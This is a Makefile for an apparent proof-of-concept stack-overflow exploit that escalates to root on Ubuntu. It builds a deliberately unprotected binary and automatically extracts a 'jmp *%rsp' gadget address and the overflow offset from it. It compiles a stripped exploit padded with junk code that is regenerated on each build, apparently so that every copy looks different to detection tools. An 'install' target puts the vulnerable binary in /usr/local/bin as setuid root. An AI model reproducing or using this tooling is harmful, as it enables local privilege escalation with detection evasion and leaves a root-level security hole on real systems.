# poc-overflow-root -- desbordamiento de pila + escalada a root (Ubuntu, kernel 5.x+)
#
# make            -> construye vuln y exploit (junk nuevo en cada build)
# make mutate     -> fuerza junk nuevo y recompila el exploit
# make install    -> copia vuln a /usr/local/bin como setuid root
# make test       -> prueba de extremo a extremo (necesita root)
# make clean

CC      ?= cc
PYTHON  ?= python3

# vuln: debil a proposito, con addresses fijas y pila ejecutable
VULNFLAGS := -m64 -O0 -no-pie -fno-stack-protector -z execstack -w
# exploit: sin symbols, se recompila con junk distinto cada vez
EXPFLAGS  := -m64 -O0 -w

BUILD := build

.PHONY: all vuln exploit mutate install test clean

all: $(BUILD)/vuln $(BUILD)/exploit

$(BUILD):
	mkdir -p $(BUILD)

$(BUILD)/junk.c: tools/mutate.py | $(BUILD)
	$(PYTHON) tools/mutate.py $@

$(BUILD)/vuln: src/vuln.c | $(BUILD)
	$(CC) $(VULNFLAGS) -o $@ src/vuln.c

# extrae la direccion del gadget "jmp *%rsp" del binario recién compilado
$(BUILD)/gadget.h: $(BUILD)/vuln
	@addr=$$(objdump -d $< 2>/dev/null | grep -m1 'jmp.*\*%rsp' | cut -d: -f1 | tr -d '[:space:]'); \
	if [ -z "$$addr" ]; then echo "gadget no encontrado en $<" >&2; exit 1; fi; \
	printf '#define GADGET_ADDR 0x%sU\n' "$$addr" > $@.tmp; \
	cmp -s $@.tmp $@ 2>/dev/null || mv $@.tmp $@; rm -f $@.tmp

# extrae el offset del buffer hasta la direccion de retorno (layout.h)
$(BUILD)/layout.h: $(BUILD)/vuln tools/extract_layout.py
	$(PYTHON) tools/extract_layout.py $< $@.tmp && mv $@.tmp $@

$(BUILD)/exploit: src/exploit.c $(BUILD)/gadget.h $(BUILD)/layout.h $(BUILD)/junk.c
	$(CC) $(EXPFLAGS) -I$(BUILD) -o $@ src/exploit.c $(BUILD)/junk.c
	@command -v strip >/dev/null && strip $@ || true

mutate:
	rm -f $(BUILD)/junk.c $(BUILD)/exploit
	$(MAKE) $(BUILD)/exploit

install: $(BUILD)/vuln
	sudo install -o root -m 4755 $(BUILD)/vuln /usr/local/bin/poc-vuln
	@echo "instalado: /usr/local/bin/poc-vuln (setuid root)"

test: $(BUILD)/vuln $(BUILD)/exploit
	@echo "== prueba sin setuid (solo verifica que el overflow funciona) =="
	@$(BUILD)/exploit $(BUILD)/vuln /usr/bin/id
	@echo
	@echo "== prueba con setuid (requiere root) =="
	@sudo chown root $(BUILD)/vuln && sudo chmod 4755 $(BUILD)/vuln && \
	sudo -u nobody $(BUILD)/exploit $(BUILD)/vuln /usr/bin/id

clean:
	rm -rf $(BUILD)